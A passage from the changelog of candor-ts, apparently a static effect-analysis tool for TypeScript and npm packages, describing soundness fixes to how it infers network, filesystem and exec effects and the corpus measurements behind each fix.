  elsewhere charges the DISPATCHING unit and never the enclosing one — measured on a class expression
  whose member IS called two lines later and still lost its `Rand` at v0.39.0. Failure direction is
  OVER-charge, the same over-approximation this engine already makes for every closure it does not mint.
  ALIASES (`go: other.method`) are excluded: referencing a function is not calling it.

  A/B, `bin/corpus-ab.py`, 47 real entries (the 7 standard TS corpus clones + 40 npm packages), key
  `entry+package+fn+hash` over a multiset of wide row values:

      v0.39.0 -> fix    ADDED 24    REMOVED 0    CHANGED 80     (inferred-only: +24 -0 ~10)
      v0.38.3 -> fix    ADDED 131   REMOVED 0    CHANGED 1007   (inferred-only: +131 -0 ~13)
      v0.38.3 -> v0.39.0 (baseline, held constant: corpus, entries, argv)
                        ADDED 110   REMOVED 3    CHANGED 991

  **REMOVED 0 against BOTH shipped arms, and no field on any changed row lost a value.** The baseline's
  three removals are the shipped sin on published npm code and all three return:
  `apollo-server-core#ApolloServerPluginLandingPageGraphQLPlayground` (lost its row and its
  `invisible: [@apollographql/graphql-playground-html]` disclosure), `ajv-formats#src.limit.<module>`
  (lost `invisible: [ajv]`), and `apollo-server-core#<structural>.requestDidStart` (drained by NESTED
  structural literals minted inside it). REACH, instrumented (`CANDOR_R519_REACH=1`, counted by
  `corpus-ab --mark`): **223 hits across 11 of 47 entries** — ajv 103, apollo-server-core 47, mongodb 32,
  zod 11, hono 11.

  Twenty-one of the 24 added rows are unchanged between v0.38.3 and v0.39.0 and so are NOT the shipped
  regression: the same orphaning has been live for LOCAL structural implementors since PART 87 minted
  them. Closing it is monotone-up against both arms, which is why it is closed here rather than filed.

- **SOUNDNESS R520 — A USAGE ERROR CREATED A DIRECTORY TREE IN THE OPERATOR'S CWD, NAMED AFTER THE
  MISTYPED ARGUMENT.** `candor-ts nonexistent-target /also-bogus` exits 2 correctly and left
  `./nonexistent-target/.candor/report.refused.json` behind: the ⟨0.32⟩ refusal marker's
  `mkdirSync(..., { recursive: true })` was a `mkdir -p` of the whole prefix path, and that prefix is
  derived from the first bare token. Found as LITTER in the candor umbrella's own checkout, by no gate.
  **candor-java and candor-swift create nothing on this argv**, so this is two engines disagreeing with
  two and no clause moves.

  The distinction the recursive form missed: ⟨0.28⟩'s fail-closed sink exists to REPLACE a previous
  run's document so a stale report cannot be read as current. A target that never existed never held a
  report, so the write had nothing to fail closed OVER. SPEC §3.1 states the direction explicitly — *"a
  marker that is lost or deleted fails open… never worse"* — which is the half this suppresses; the
  marker still lands wherever the target EXISTS, `.candor` created for it, and the fixture asserts that
  control on a FRESH project so the fix cannot become a mute.

  REVERT-TESTED, not reasoned: with `scan.mjs` at `acc169a` and this `test.mjs`, exactly ONE check goes
  red — the one that pins the row — and both controls stay green. Corpus A/B over 197 real npm packages
  (`bin/corpus-ab.py`, wide key): `ADDED 0  REMOVED 0  CHANGED 0` with **REACH 0** on a marker placed in
  the changed branch — a ZERO-REACH A/B, not an inert change: a corpus of successful scans never reaches
  a refusal path, so the fixture is the whole of the evidence.

## [0.39.0] — 2026-09-20

- **⚠ SOUNDNESS R512 — A STRUCTURAL IMPLEMENTOR OF A FOREIGN ABSTRACTION IS R475'S SHAPE, ONE SPELLING
  OVER.** `registerStructuralImpl`'s climb filtered its contextual type to `projectFiles`, so

      const crossterm: Backend = { size() { …net… } }    // Backend declared by a DEPENDENCY

  registered nowhere and published NO `interfaceUnion` entry, while the byte-equivalent
  `class Crossterm implements Backend { size() { …net… } }` published `iface#Backend.size -> ['Net']`
  and reached the chained consumer. **MEASURED on a three-package chain byte-identical but for that one
  line** (the consumer's `appSize` and the abstraction's package asserted identical across arms): the
  consumer read `inferred: []`, `unresolved: false`, NO `invisible` — a purity claim under ⟨0.21⟩ — and
  `deny Net appSize` exited **0** where the named arm exited **1**. The structural object literal is
  idiomatic TypeScript, not an exotic case. Pre-existing; not widened by the ⟨0.39⟩ port.

  The fix has two halves, and the second is the one that keeps it from trading the sin for a flood:

  1. A foreign abstraction's structural implementor registers in `foreignInterfaceImpls` and its members
     are minted, so obligation 2 publishes under the OWNER's prefix exactly as the nominal arm does. The
     **adjacent** hole went with it — a foreign `implements` on a class EXPRESSION, which was local-only
     too, and which `.name?.text` called "named" while its members are minted `<structural>.m`, so the
     name lookup read nothing either.
  2. **The union emitter now reads an unnamed implementor's member through its MINTED UNIT** — the same
     `nodeName` lookup `localImplTargets` (obligation 3's local half) and the in-scan dispatch site have
     always used — instead of conceding "no name, therefore `Unknown`". Implementors are split by what
     can ANSWER for them (a ClassDeclaration through `localEffs`, everything else through its member
     unit), and the blanket hedge survives only where a member genuinely cannot be read, decided per
     MEMBER on the same `allResolved` condition. Without this, every package writing
     `const plugin: SomeDepIface = { … }` would publish `dep#Iface.m -> ['Unknown']` whatever the
     implementor does, handing an inherited hedge to all of its consumers — closing the silence by
     flooding the other channel, which ⟨0.39⟩'s cost model forbids in both directions.

  **THE KEY IS CHECKED AGAINST A REAL PACKAGE, and the platform surface mints none.** One predicate
  (`isPublishableForeignIface`) now serves both arms, and it tests the FILE (`declIsNodeTypes`) rather
  than the module NAME, because `declModule` derives `util`, `events` and `stream` out of `@types/node`
  and npm ships real packages under all three. Calibrated by deleting the guard: the same fixture then
  publishes `util#InspectContext.stylize`, a key no scan can ever answer. This family has shipped such a
  key twice (rust `io#Write::write_all`, swift `DepLib#String.lowercased`).

  **A/B OVER 524 REAL NPM PACKAGES** (`bin/corpus-ab.py`; PRE = `ee844f0`, POST = this change,
  `--allow-js`, identical entries): **ADDED 387 · REMOVED 8 · CHANGED 46** (`inferred` key: +387 −8 ~15).
  Of the 387 added rows, 337 are union entries and **all 337 are under a FOREIGN prefix that names a real
  package present on disk and reachable from the publishing entry** — `ast-types` from `degenerator`,
  `find-my-way` from `fastify`, `css-select` from `cheerio`, `jackspeak` from `glob`,
  `apollo-server-plugin-base` from `apollo-server-core`; **zero** under a platform prefix. The other 50
  are the newly minted structural member units.

  **EVERY LOST ROW AND EVERY LOST EFFECT WAS TRACED TO A BODY**, and they are two mechanisms, both
  precision gains rather than withdrawals:

  · **Five dropped union entries** (`ajv#MakeMergeFuncArgs.mergeValues`, `mongodb#LogConvertible.toLog`,
    `apollo-server-core#ResponseNamePath.child`/`.toArray`,
    `apollo-server-core#InternalApolloServerPlugin.__internal_plugin_id__`) were the blanket
    `hadUnnamed → ['Unknown']` hedge. Read from source, every implementor of each is genuinely pure —
    `ResponseNamePath`'s are two named classes plus one object literal whose `toArray` throws and whose
    `child` returns `this` — so the union is now empty and absence states the purity it really has.
  · **Eight rows lost an effect to RE-ATTRIBUTION.** Minting a nested literal's members moves those
    bodies out of the enclosing unit: `@apollo/utils.sortast`'s `sortAST` passes a `graphql` visitor
    literal to `visit`, and its `Unknown` now sits on the sixteen visitor methods that actually perform
    it rather than on `sortAST`, which only calls `visit`. **This is not new behaviour, it is the
    existing behaviour reaching one more spelling**: a literal typed to a LOCAL interface has been
    minted (and its enclosure uncharged) since PART 87 — measured on `ee844f0`, a factory returning a
    locally-typed effectful literal is already ABSENT — and §4 ⟨0.39⟩ describes the precedent the same
    way, charging a closure by containment and *"a passed abstraction implementor nothing"*. Every lost
    effect was matched to the ADDED row that now carries it, and **no package-scope gate verdict moved**:
    `deny Net`/`deny Unknown`/`deny Fs`/`deny Exec` over all six affected packages are byte-identical
    pre and post (24 of 24 cells).

  Determinism checked over three runs each on `apollo-server-core`, `degenerator` and `fastify`.
  Two existing PART 87 rows moved their expectation from `['Unknown']` to `['Fs']` — the same property,
  a stricter answer — and keep a not-pure/not-absent conjunct so the original defect still reds them.

- **⚠ SPEC §4 ⟨0.39⟩ — THE CHAINED-DISPATCH UNION. candor-ts is the third engine to port it (SOUNDNESS
  R475, conformance PART 92).** The defect is a TOGGLE running the wrong way: a library whose public
  abstraction has ZERO local implementors gave a chained consumer a disclosed `Unknown`; adding ONE PURE
  implementor to that library SILENTLY CERTIFIED the consumer pure. So **adding a pure implementation to
  a library removed a disclosure from every consumer of it** — the ⟨0.21⟩ cardinal sin by a route no
  single scan can see. This engine has a longer history with it than the others: ⟨0.23⟩ records that the
  SILENT-PURE form was candor-ts-specific while the other three fell to a disclosed `Unknown`.

  Three obligations, none separable, because the effectful implementor lives in a THIRD package —
  neither the dispatching dependency nor the consumer:

  1. `dispatchesOn` names the abstraction members a row dispatches on, **even when the row is otherwise
     PURE** — the deliberate exception to §2 rule 3, because that row's ABSENCE was the purity claim.
     Recorded at the in-scan bounded-CHA site and at both external-call arms (the MIDDLE-PACKAGE case,
     SOUNDNESS R504: a package that dispatches over a DEPENDENCY's abstraction owns neither it nor any
     implementor of it), and recorded WHATEVER the CHA answered — the toggle runs between zero
     implementors and one, so a field recorded only on the indeterminate branch is absent in exactly the
     arm that needs it. TRANSITIVE, carried by the same least fixpoint the effects already traverse.
     The PLATFORM type surface is excluded on a FILE test (`@types/node`, the TypeScript lib): no scan
     can publish a union under such a key, and a `dispatchesOn` value nothing can answer is noise.
  2. A package implementing a **FOREIGN** abstraction publishes its `interfaceUnion` entry keyed under
     the **OWNING** package — `ratatui_core#Backend.size`, not ours. No new spelling rule: it is the
     ⟨0.23⟩ `typeSurface` rule, fully qualified in the owning package's own entry-hash namespace, so a
     consumer resolves it with its ORDINARY `crossDeps` lookup. Both arms carry it — the in-scan
     `implements` clause and the published-package shape read out of the typings, where the rule used to
     be "an interface owned by another package is dropped". Live on real code: `puppeteer-core`
     publishes `chromium-bidi#BidiTransport.sendMessage`, `apollo-server-core` publishes
     `@apollo/utils.keyvaluecache#KeyValueCache.get`/`.set`.
  3. The consumer unions per key — every chained entry carrying it (resolved as a least fixpoint over
     `crossDeps`, since a key's own cell may itself dispatch) **plus its own visible implementors**, and
     the latter as ordinary call EDGES so the effects flow through the same fixpoint rather than being
     copied before they are computed. Bounded by the same `CHA_FANOUT_LIMIT`, hedged on the same
     completeness condition, and refused outright when two same-named local interfaces claim one key —
     the never-guess rule the union EMITTER already applied, now applied to the JOIN as well.

  **`interfaceUnion` is NO LONGER GATED.** It rode behind `CANDOR_WORKSPACE_CHAIN` while §2 ⟨0.23⟩ read
  "gated until a floor rung pins it". This is that rung, and the gate is exactly WHY the toggle survived
  default scans: a default scan of the library published nothing for a default scan of the consumer to
  join.

  **A FOREIGN UNION ENTRY IS NOT COVERAGE OF THE PACKAGE IT NAMES** — reading `effimpl`'s
  `iface#Backend.size` as "iface was analysed" would delete `invisible: [iface]` from every call into
  iface that nobody analysed, which is R475's own shape manufactured by R475's own fix. Fail-CLOSED on a
  report with no `package`: nothing there proves the key is the producer's own.

  **AND UN-GATING CHANGED THE PRODUCER'S OWN GATE VERDICT, IN THE FABRICATION DIRECTION.** A synthetic
  `interfaceUnion` entry is a BODILESS declaration and performs nothing, but it was being scored as an
  AS-EFF-006 violation: measured, `deny Unknown` went exit 0 → 1 over a package whose own `stringify`
  resolved its dispatch PRECISELY, the union's `Unknown` being an artifact of what the wire can name (a
  structural implementor has no class name to key on). Such entries are now DISCLOSED on stderr and not
  scored, on BOTH verdict routes (`scan --policy` and `gate --report`, §3.1 byte-equality), each
  implementor still gated under its own entry. candor-java measured the identical flip.

  **Measured over 524 real npm packages** (PRE = the released engine, POST = this change, `--allow-js`,
  identical entries): `inferred` **ADDED 173 · REMOVED 0 · CHANGED 4**; wide value **CHANGED 2602**, of
  which **2602 changed `dispatchesOn` and nothing else**. **ZERO rows lost anything** — not an effect,
  not `invisible`, `incomplete`, `unknownWhy`, `netClass`, `calls` or the `unresolved` marker. The four
  `inferred` gains are all `['Unknown'] → ['Clock','Unknown']` in `apollo-server-core` and are ground-
  truthed to a body: `UnboundedCache implements KeyValueCache` (a FOREIGN abstraction) and its
  `get`/`set` call `Date.now()`, so a real `Clock` that used to stop at the package edge now reaches
  `processGraphQLRequest`, `runHttpQuery`, `processHTTPRequest` and `executeOperation`. Of the 173 added
  rows, 149 are union entries (4 of them under a FOREIGN package's prefix) and 24 are pure dispatching
  rows. 269 distinct `dispatchesOn` keys over 15,099 references, none of them platform.

- **⚠ `path` and `impact` REFUSE an ambiguous function selector instead of answering about an arbitrary
  one (SOUNDNESS R507, the class R497 closed in candor-java).** Note the asymmetry that IS the defect:
  both verbs have refused at exit 2 when ZERO functions match for a long time — only MANY was answered
  silently. MEASURED on this engine against the released build: over two classes both declaring
  `resolveCredentials`, one of which runs `execSync`, `path resolveCredentials Exec --json` returned
  `{"effect":"Exec","fn":"resolveCredentials","path":[]}` **at exit 0** — *this function does not reach
  Exec* — and `impact resolveCredentials` returned `fn: AnonProvider.resolveCredentials` with
  `affected: ["useProc"]`, a blast radius belonging to the other function attributed to this one. A
  negative is a claim in this family, so a negative about a substituted subject is a fabricated claim.
  Both now exit 2 and name every candidate, on the human channel, the `--json` channel and the MCP
  tools. This engine already had R497's OTHER half — `matchTier` anchors on a `[.$#]` boundary — so an
  EXACT match still resolves alone and is never counted as ambiguity.

  **Verb-sweep boundary, stated.** The verbs taking a function selector are `show`, `callers`, `impact`,
  `path`, `whatif` and `fix`. `show`/`callers`/`whatif` answer over the WHOLE best-tier set — several
  matches WIDEN the answer rather than substituting a subject (`callers` and `whatif` both return every
  candidate in `of`), so refusing there would reject a question they answer correctly; measured, not
  assumed. `fix` picks, but PREFERS a tier match that performs the effect, so it cannot emit "nothing to
  hoist" while a sibling performs it. All four are left alone deliberately and pinned as such.


## [0.38.3] — 2026-09-16

- No engine change since 0.38.2 (R439, the condition-map silent under-report, shipped in that release).
  Released to keep the family line aligned at 0.38.3.

## [0.38.2] — 2026-09-15

- **A `package.json` subpath-`imports` CONDITION MAP no longer resolves one arm silently (SOUNDNESS
  R439 — a cardinal-sin fix).** `"imports": {"#impl": {"node": "./a.js", "browser": "./b.js"}}` resolves
  to exactly one arm, so a caller whose effects arrived through the OTHER arm was ABSENT from
  `functions[]` — which under ⟨0.21⟩ is an affirmative purity claim. Measured on two trees differing only
  in which condition NAME carried the effectful file: `deny Fs` exited 0 one way and 1 the other. The
  caller now discloses `Unknown` with `unknownWhy: ["ambiguous:condition-map #impl"]`, so both orders
  agree and both exit 2 (fail-closed incomplete). Effects are NOT unioned across arms: which arm a call
  has is a cross-engine question, and charging a body that may never run would be fabrication. A
  single-arm subpath import (the common shape) is unaffected.

## [0.38.0] — 2026-09-14

- **Spec floor 0.37 → 0.38.** This engine is a DECLARED EXCLUSION from the ⟨0.38⟩ rung's conformance
  part (PART 89), and the reason is not the one that used to be written down. It was recorded as "no
  such construct"; that is false. `package.json` `imports`/`exports` **condition maps** ARE a
  mutually-exclusive configuration arm set, this engine reads them through `moduleResolution: NodeNext`,
  and it resolves ONE condition and drops the others **with no disclosure** — measured as a
  differential, two trees identical but for which condition NAME carries which file, answering the same
  scoped `deny Fs` with **exit 1 and exit 0** over a real write, `unanalyzed` and `incompleteSurfaces`
  both absent. That is **SOUNDNESS R439**, a ⟨0.21⟩ break rather than a ⟨0.38⟩ one, and it is OPEN at
  this release. It is excluded from PART 89 because that part's fixtures are source-level arms, **not
  because the shape is absent or harmless.**

- **`package-lock.json` had described 0.16.0 since 0.16.0 — 21 releases.** Wrong `version`, and missing
  three `bin` entries `package.json` declares (`candor-ts-sensitivity`, `candor-ts-transitive-recall`,
  `candor-ts-verify`). Every `npm install` rewrote it, so any tree that installed dependencies became
  dirty. Found from the other end: candor-spec's conformance suite installs here when `node_modules` is
  absent, npm rewrote the lock mid-suite, and a new mid-run engine-tree guard reported this repo as
  MOVED. `npm ci` verified clean against the corrected lock.


## [0.37.0] — 2026-09-13

- **R410 — the derived assertion read the RUNTIME, not the authority the engine classifies from.**
  `scan.mjs` classifies from `@types/node`; the row derived from the runtime `node:dns`. On node v22.12
  the runtime has no `resolveTlsa` while the types DO declare it, so the defect the row pins was reachable
  locally with the row GREEN. It reddened CI only because the runner's node was newer — a coincidence, not
  the row working. A PRIMARY row now reads `@types/node/dns.d.ts`, calibrated both ways.
- **`dns.resolveTlsa` was missing from `NET_ESTABLISHING`** — a Net call contributing no host, so nothing
  marked the surface incomplete and a benign sibling literal certified a caller-controlled target.
- **`isReport` called a real candor-rust sidecar a REPORT.** Seven chained `endsWith` calls, missing
  `layerreach`, which candor-rust really writes: a `map --json` over a good rust report flipped to the
  INCOMPLETE shape with two malformed-report diagnostics. SPEC §2.2's reserved set now has ONE owner in
  `scan-core.mjs`, and both narrowings derive from it with their exclusions NAMED.
- **Spec floor 0.36 → 0.37** (the STAT-LOCATOR rung), and `assert-audit` + `workflow-check` now run in CI.

- **⚠ A locator that is DETERMINED is determined however it reaches the call — SOUNDNESS R416.**
  `const p = "/tmp/benign"; fs.writeFileSync(p, "")` published `paths: null` and marked
  `incomplete: ["Fs"]`, so `allow Fs /tmp/benign` REFUSED a fully determined write, while the inline
  spelling one line away was captured. rust credits a plain local and a `const`, java and swift credit
  it; ts was the worst of the four (conformance `gen_stat_locator.py`, arm `a4local`: `rc=1 ✘` → `rc=0
  ok`, with `a1arg` and `a3handle` unchanged). The path position now reads `constStringValue` — the
  resolver the Net surface has used for the identical question since ⟨0.29⟩ — so nothing new decides
  what a determined value is.

  It fails CLOSED, so this is precision rather than soundness; it is here now because "captured" has to
  be a VALUE fact before any further rung marks a surface incomplete for want of a captured locator, or
  every such rung compounds the over-mask. Under-approximation stays: a `let`, a parameter, a
  concatenation and a `path.join` are all still invisible and still mark `incomplete`.

  **Priced, and the reach is ZERO — recorded as that and not as a safety result.** 7-project A/B
  (axios, got, hono, zod, execa, zx, chalk), PRE a worktree at HEAD: 550 rows both arms, ADDED 0 /
  REMOVED 0 / CHANGED 0 on every key, **0 marks**. The branch itself is reached 1,473 times on
  candor-ts's own source and resolves nothing — real code computes its paths — so the widening is
  measured as inert on this corpus rather than assumed safe. The first run of that probe printed its
  summary line unconditionally and `corpus-ab.py --mark` counted a flattering "7 hits across 7
  entries"; the instrument was fixed, not the number.

- **The four call-classification name sets are module-scope exports (`scan-core.mjs`), so they can be
  ASSERTED.** `CONNECTING_CTORS`, `NET_ESTABLISHING`, `FS_USE_VERBS` and `EXEC_USE_VERBS` lived ~740
  lines inside `visitCalls`: unimportable, so every claim about them had to be a hand-copied spelling in
  a fixture — the way R109 and R110 drifted apart. A move, no behaviour change. With them importable,
  R410's resolver family is now pinned by IDENTITY against `node:dns` itself (the module's own
  DNS-querying exports, the `dns/promises` twins and the `Resolver` prototype), which reds the row if
  node adds a resolver, plus the two boundaries nothing guarded: no Net use-verb in `NET_ESTABLISHING`,
  no path-taking verb in `FS_USE_VERBS`. R410 shipped with none of this — `bin/assert-audit.sh` says so
  of its commit, and that verdict on that range is permanent; what changes is that the rule now has
  something beside it that fails if the rule is wrong.

- **`mcpName` in `package.json` — npm's ownership check, which is NOT the crates.io one.** The MCP
  Registry verifies an npm package's namespace from a `mcpName` field; the `mcp-name:` README marker is
  the *crates.io* convention and was carried across without checking it transfers. The 0.36.2 publish
  surfaced it registry-side: `missing required 'mcpName' field`. Because 0.36.2 is already on npm without
  the field and npm does not allow republishing a version, the registry listing lands with the next
  release.

- **The MCP Registry job no longer gates a release.** It publishes discovery metadata to a third-party
  preview registry; its failure means candor is not *listed*, and cannot affect an install, since the npm
  package is live and `npx` resolves it. Without `continue-on-error` its failure reddened the whole
  publish workflow, and `release-preflight` [10] then refused to cut the UMBRELLA — which had nothing to
  do with it. The failure stays visible as failed-but-ignored.


## [0.36.2] — 2026-09-12

- **The DNS resolver family was missing from `NET_ESTABLISHING`, and its absence was a GATE BYPASS —
  SOUNDNESS R410.** `dns.resolve` classifies Net, so a resolver call carried the effect while contributing
  no host; with the list not naming it, nothing marked the host surface incomplete and a benign sibling
  `fetch("https://api.stripe.com")` certified a caller-controlled DNS target — `allow Net api.stripe.com`
  exit **0**. Widened to the whole family (`lookup`, `lookupService`, `reverse` and every `resolve*`),
  written out rather than the spelling in hand, since `dns/promises` and the `Resolver` class share these
  member names.

  Measured both directions plus both controls: the masked arm goes 0 → 1; the sibling-free control was
  already caught; **the fabrication control holds — `dns.resolve(host, "TXT")` reports `hosts: null` with
  `incomplete: ["Net"]`, so the rrtype string is NOT captured as a host** (the locator-position trap that
  caught two earlier fixes in this family); and a literal-only `fetch` still certifies at exit 0.

  **Reach on the corpus is ZERO and is recorded as such, not as a safety result.** The 7-project A/B
  (axios, got, hono, zod, execa, zx, chalk) is 550 rows pre and post, ADDED 0 / REMOVED 0 / CHANGED 0 —
  but the only `dns` references in that corpus are one import inside an axios *test* file and one *doc
  comment* in got, so the corpus cannot reach this branch. It is a no-regression result; the fixture is
  what proves the branch fires.

  **The shape problem this does NOT fix, stated rather than left implied:** `NET_ESTABLISHING` is an
  inclusion list, so forgetting a member under-reports — the opposite of `FS_USE_VERBS`/`EXEC_USE_VERBS`,
  where forgetting over-charges and is safe. candor-java's Net surface is sound precisely because it uses
  the general rule instead of a list. Inverting this into a use-verb denylist is the durable repair and
  carries its own over-charge bill to price.


## [0.36.1] — 2026-09-11

- **No engine change in this cut.** This release is a family build bump: the analysis changes are in candor-rust and candor-swift (see their changelogs), and the spec did not move. This engine's classifier, gate and report behaviour are unchanged from 0.36.0.

## [0.36.0] — 2026-09-09

- ⚠ **The dispatch owner is now verified against the TYPE CHECKER, and the node-kind denylist is gone —
  SOUNDNESS R367.** R355 and R359 decided whether a type literal's enclosing declaration could be named
  as the owner by enumerating syntax positions to stop at. That is a syntactic proxy for a semantic
  question, and it was wrong in both directions: too narrow (it missed the interface spelling) and, once
  widened, too broad — `type RO = Readonly<{ m(): void }>` genuinely has `m`, and demoting it turned a
  firing `deny Unknown[dispatch]` green on a real owner. The engine now asks the checker whether the
  candidate owner's type actually has that property, and fails loud: any uncertainty keeps the owner.
  Effect sets are unchanged across 41,669 corpus rows and no `dispatch:` token moved; the visible change
  is `callback:` details becoming more informative.


- ⚠ **Three more phantom dispatch owners — SOUNDNESS R359.** R355 stopped the ancestor walk at a
  class property and not at the interface or type-alias spelling of the same thing, nor at a literal
  in a type argument: `interface I { cb: { m(): void } }`, `type W = { inner: { m(): void } }` and
  `type L = Array<{ m(): void }>` all named an owner that does not declare the member. Ground-truthed
  on zod, whose `CustomCheck` declares `_zod` and not the `check` it was credited with. Over-approximate,
  never silent; `inferred` unchanged across 41,669 corpus rows, so no gate verdict moves.

- ⚠ **A dispatch reason named an owner that does not declare the member — SOUNDNESS R355.** R284's
  ancestor walk climbed out of the type position, so four shapes named a phantom owner on real code:
  a literal in a method body (eslint's `SourceCode.traverse`), a literal in a class field (zx's
  `ProcessPromise.bus`, which named a real but different method), a type-parameter constraint (the
  class named as owner of its own constraint's member), and an inline property type. The dotted
  `dispatch:<owner>.<member>` detail is normative and conformance-compared, and the frontier builds
  edges from it. Over-approximate, never silent. Fixed with a denylist of value-position boundaries,
  so an unforeseen node kind over-fires visibly rather than silently demoting a real owner. A/B over
  28 packages, 41,669 rows: `inferred` CHANGED 0 — no effect set moves, so no gate verdict can move.

- ⚠ **An unknown flag's OPERAND was resolved as the refusal-marker target, and CLOBBERED a file
  there — SOUNDNESS R233.** `candor-ts --scope src` refuses at the unknown flag with the right exit 2,
  but the ⟨0.32⟩ refusal marker is written to the prefix the run WOULD have used, and `preScan`
  resolved that from the first bare token — which on that argv is the rejected flag's operand. The
  parse loop never reaches it, so the marker was written into `src/.candor/`, creating that directory
  in the operator's tree and REPLACING any marker already there. Measured with a decoy at the operand
  path: clobbered before, untouched after. The rust sibling of this is R232.

- **⚠ CARDINAL SIN FIXED (SOUNDNESS R259) — A UNION RECEIVER DROPPED EVERY ACCESSOR NOT PRESENT IN
  ALL ARMS, AND R245 FIXED THIS QUESTION ONE CALL TOO LOW.** R245 fixed `accessorsFromSym` — one
  synthesised symbol carrying several declarations — and its own commit message states the rule this
  level did not implement: *"a union receiver is a disjunction — ANY arm may be the runtime value — so
  the sound answer is the UNION of the arms' accessors."* Every whole-object arm takes its property
  LIST from `type.getProperties()`, which on a union returns only what is present in EVERY constituent,
  so an accessor declared on ONE arm never reached the (already-correct) helper. Proven against the TS
  API: for `x: Aa | Bb` where only `Aa` declares `token`, `getProperties()` is `[other]` and
  `getProperty("token")` is null.

  EXECUTED, node 22.12.0, 1 real `fs.appendFileSync` per cell counted by reading the log back, over a
  GENERATED matrix — 46 cells silent, caller ABSENT from `functions[]` in every one, and on the caller
  ALL EIGHT policy forms exit 0 (blanket `deny Fs`, `deny Unknown`, `deny Fs Unknown`, `pure <caller>`,
  `deny Fs <caller>`, and the three reason-scoped ones) with the scoped rules BINDING:

  | union at the site | silent arms, of those that typecheck |
  |---|---|
  | `Aa \| undefined` / `Aa \| null` | assign-source, `JSON.stringify`, `structuredClone`, spread, rest — 5/5 |
  | `Aa \| string` | + `Object.assign` target, `Object.entries`, `Object.values` — 6/6 |
  | `Aa \| Bb`, `Aa \| { … }`, `(f ? a : b)` | + `Reflect.get`, `Reflect.set` — 10/10 each |
  | narrowed by `?? ` or `if (!x)` | **0/12 each — correct today and unchanged** |

  Blanket `deny Fs` is red elsewhere in the module only when the object's PRODUCER is in scope; when
  the object arrives as a parameter, nothing anywhere goes red. The fix fails in the OVER-CHARGE
  direction (an arm that cannot be the runtime value at this site), never silence — the same trade
  `accessorsFromSym`'s `every` already makes one level down.

  **Prevalence was filed as 0 in 1,652 rows; a wide-key A/B over fresh clones found it is not.** hono
  gains 5 rows and changes 1 more (`HonoRequest.#cachedBody` and the four body accessors that call it),
  from `JSON.stringify(body)` where `body: BodyInit` — a union whose `ArrayBuffer` arm declares
  `detached` / `maxByteLength` / `resizable`. Those disclosures are the pre-existing R115 residual, not
  a new one: **an identical non-union `JSON.stringify(x: ArrayBuffer)` is charged the same way on both
  arms** (measured), because `ArrayBuffer` is an `interface` in lib.d.ts and `classBodiedGetter` can
  only exclude accessors declared in a `class` body. The union arms have simply joined the answer the
  single-arm receiver already had, which is the convergence property this fix is for. That residual is
  reported open, not narrowed here.

- **⚠ SPEC CONFORMANCE (SOUNDNESS R284) — AN UNNAMEABLE-OWNER MEMBER DISPATCH WAS KINDED `callback:`,
  WHICH SPEC §4 ⟨0.24⟩ NAMES AND REJECTS — AT THREE SITES, NOT THE ONE THE ROW HANDED US.** (Row id
  supplied by the coordinator.) `dispatchWhy` decides §4's class from whether an OWNER STRING could be
  formed, so a producer that fails to form one silently demotes a member dispatch from `dispatch` to
  `indirect` and narrows every `deny E Unknown[dispatch]` gate in the field. The producing arm read
  `sigDecl.parent?.name`, which an `InterfaceDeclaration` has and a `TypeLiteral` never does:

      interface Shape { m(): void }   x.m()  ->  dispatch:src.a.Shape.m
      type Shape = { m(): void };     x.m()  ->  callback:m

  — a pure spelling difference in TypeScript. Grepping the MECHANISM ("a site that forms a
  `dispatch:`/`callback:` owner") rather than the arm in hand found two more:

  * the **>12-override family** arm emitted an UNQUALIFIED `dispatch:Shape.m` where every other site
    emits `mod.Owner.member`; the consumer's `^dispatch:(.+)\.([^.]+)$` then yields owner `Shape`,
    which matches no `declaringType` qual, so the frontier can never resolve it. The producing arm's
    comment asserted "the other emission sites produced none" of the 1,234 malformed strings measured
    on a 15-repo corpus — true of that corpus, false of the code; a 14-subclass fixture produces one
    on demand. The repo's own test enshrined the bare form and called it "canonical".
  * `reflect:accessor:` took its owner from the same `parent?.name`, with `?? "?"`, so a type-alias
    accessor disclosed `reflect:accessor:?.val` where the interface spelling disclosed
    `reflect:accessor:Shape.val`.

  All three now go through one helper. **NOT claimed:** a fully anonymous inline literal
  (`function f(x: { m(): void })`) still has no owner to name and stays `callback:`, because §4
  reserves `dispatch:` for an owner AND member both known. That residual is stated, not closed.

  **Gate impact, both directions, measured with the real gate on fresh clones** (183 rows changed
  across 1,726; no effect gained or lost anywhere, and blanket `deny Unknown` is unmoved):

  | repo | `deny Unknown[dispatch]` | `deny Unknown[indirect]` | blanket `deny Unknown` |
  |---|---|---|---|
  | got | 0 → 63 — **exit 0 → 1**, the gate was passing entirely | 141 → 116 | 198 → 198 |
  | hono | 40 → 137 | 386 → 385 | 425 → 425 |
  | zod | 120 → 125 | 854 → 852 | 932 → 932 |
  | zx | 0 → 15 — **exit 2 → 1** | 93 → 92 | 94 → 94 |

  `[indirect]` falls by only 29 rows in total because most carry several reasons and keep an
  `indirect` one, so this does not disarm `[indirect]` gates wholesale.

- **⚠ CARDINAL SIN FIXED (SOUNDNESS R283) — A TYPE-PARAMETER KEY WAS READ AS PROVABLY-NOT-A-SYMBOL,
  AND ONE ARM PASSED BY ACCIDENT.** (Row id supplied by the coordinator.) `keyCouldNameAccessor` is
  R247's one authority for "could a runtime key of this TYPE ever name this property?", and it tested
  `flags & (ESSymbolLike | Any | Unknown)`. A TYPE PARAMETER's flags are `TypeParameter` — neither
  symbol-ish nor wild — so the guard read FALSE, the key was treated as provably not a symbol, and
  every symbol-named accessor was excluded as unreachable. The helper's own comment says it "lifts
  entirely when the key's own type could hold the other kind (`PropertyKey`, `symbol`, `any`,
  `unknown`)": true of those four SPELLINGS, false of a type parameter CONSTRAINED to them — a safety
  sentence written by the commit that needed it.

  MEASURED through the TS API at `9a0cfd9`: `k: K` where `K extends PropertyKey` has flags 524288
  (`TypeParameter`), `keyMayBeSymbol` FALSE, and `getBaseConstraintOfType` returns `PropertyKey`,
  whose arms answer TRUE. EXECUTED, 1 real invocation per cell, over a class whose only accessor is
  `get [SYM]()`:

  | key type | `Reflect.get` | `Reflect.set` | `s[k]` | `s[k] = v` |
  |---|---|---|---|---|
  | `K extends keyof Src` | SILENT | SILENT | SILENT | SILENT |
  | `K extends symbol` | SILENT | SILENT | *(type error)* | *(type error)* |
  | `K extends PropertyKey` | SILENT | **discloses — by accident** | *(type error)* | *(type error)* |

  **That last cell is why the fix reads the CONSTRAINT rather than adding spellings.** `Reflect.set`'s
  lib.d.ts `propertyKey: PropertyKey` is NON-generic, so the checker handed the helper `PropertyKey`
